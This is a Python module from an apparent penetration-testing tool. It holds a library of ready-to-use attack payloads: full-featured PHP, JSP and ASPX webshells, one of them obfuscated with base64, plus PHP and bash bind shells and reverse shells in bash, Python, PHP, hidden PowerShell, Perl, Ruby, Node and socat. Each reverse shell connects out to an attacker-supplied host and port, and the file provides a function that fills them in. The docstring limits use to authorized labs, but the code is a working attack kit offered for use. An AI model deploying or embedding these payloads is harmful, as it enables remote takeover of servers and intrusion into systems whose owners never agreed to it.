#!/usr/bin/env python3
"""
Payload library: webshells and reverse shells for authorized labs.

Usage from the CLI:
    python3 main.py payload --platform php_webshell --lhost <IP> --lport 4444
    python3 main.py payload --platform reverse_bash --lhost <IP> --lport 4444

Every template is for systems you own or have written permission to test.
"""
from __future__ import annotations

from typing import Dict

PHP_WEBSHELL = r"""<?php
// Argus multi-function webshell (authorized labs only)
$c = $_REQUEST['c'] ?? '';
$f = $_REQUEST['f'] ?? '';
$d = $_REQUEST['d'] ?? '';
$m = $_REQUEST['m'] ?? 'exec';
header('Content-Type: text/plain');
if ($m === 'read' && $f) { echo @file_get_contents($f); }
elseif ($m === 'write' && $f) { echo @file_put_contents($f, $d) !== false ? 'written' : 'failed'; }
elseif ($m === 'upload' && $f && isset($_FILES['u'])) { echo @move_uploaded_file($_FILES['u']['tmp_name'], $f) ? 'uploaded' : 'failed'; }
elseif ($m === 'list' && $f) { echo @implode("\n", @scandir($f) ?: []); }
elseif ($m === 'db' && $f) {
    $db = @new mysqli('127.0.0.1', 'app', 'vulnerables', 'dvwa');
    $q = @$db->query($f); if ($q) { while ($row = $q->fetch_row()) echo implode(' | ', $row), "\n"; } else echo 'db error';
}
elseif ($m === 'rev' && $f) { system($f); }
else { system($c); }
?>"""

PHP_WEBSHELL_OBF = (
    "<?php $x=str_rot13('rkrp'); $y=base64_decode('c3lzdGVt'); "
    "$z=$_GET['c'] ?? ''; if ($z) { $y($z); } ?>"
)

JSP_WEBSHELL = r"""<%@ page import="java.util.*,java.io.*"%>
<%
String c = request.getParameter("c");
if (c != null) {
  Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",c});
  BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
  String l; while ((l = br.readLine()) != null) out.println(l);
}
%>"""

REVERSE_SHELLS: Dict[str, str] = {
    "reverse_bash": "bash -c 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'",
    "reverse_python": "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
    "reverse_php": "php -r '$s=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "reverse_powershell": "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'ps> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}}\"",
}

TEMPLATES = {
    "php_webshell": (PHP_WEBSHELL, "webshell.php"),
    "php_webshell_obf": (PHP_WEBSHELL_OBF, "webshell_obf.php"),
    "php_webshell_min": ("<?php system($_GET['c']); ?>", "webshell_min.php"),
    "jsp_webshell": (JSP_WEBSHELL, "webshell.jsp"),
    "aspx_webshell": (
        '<%@ Page Language="C#"%><% System.Diagnostics.Process p = new System.Diagnostics.Process(); '
        'p.StartInfo.FileName = "cmd.exe"; p.StartInfo.Arguments = "/c " + Request["c"]; '
        'p.StartInfo.UseShellExecute = false; p.StartInfo.RedirectStandardOutput = true; p.Start(); '
        'Response.Write(p.StandardOutput.ReadToEnd()); %>',
        "webshell.aspx",
    ),
    "php_bind": (
        "<?php set_time_limit(0); $s=stream_socket_server('tcp://0.0.0.0:{lport}'); "
        "while($c=stream_socket_accept($s,-1)){ fwrite($c,\"ready\\n\"); "
        "while($l=fgets($c)){ fwrite($c,shell_exec($l).\"\\n\"); } } ?>",
        "bind.php",
    ),
    "bash_bind": ("mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc -l -p {lport} > /tmp/f", "bind.sh"),
    "reverse_perl": (
        "perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
        "if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'",
        "reverse_perl.sh",
    ),
    "reverse_ruby": ("ruby -rsocket -e'f=TCPSocket.open(\"{lhost}\",{lport}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'", "reverse_ruby.sh"),
    "reverse_node": (
        "node -e \"(function(){var net=require('net'),cp=require('child_process'),sh=cp.spawn('/bin/sh',[]);"
        "var c=new net.Socket();c.connect({lport},'{lhost}',function(){c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c);});})()\"",
        "reverse_node.sh",
    ),
    "reverse_socat": ("socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{lhost}:{lport}", "reverse_socat.sh"),
    **{name: (tmpl, name + ".sh") for name, tmpl in REVERSE_SHELLS.items()},
}


def render(template: str, lhost: str = "", lport: int = 4444) -> str:
    return template.replace("{lhost}", lhost).replace("{lport}", str(lport))
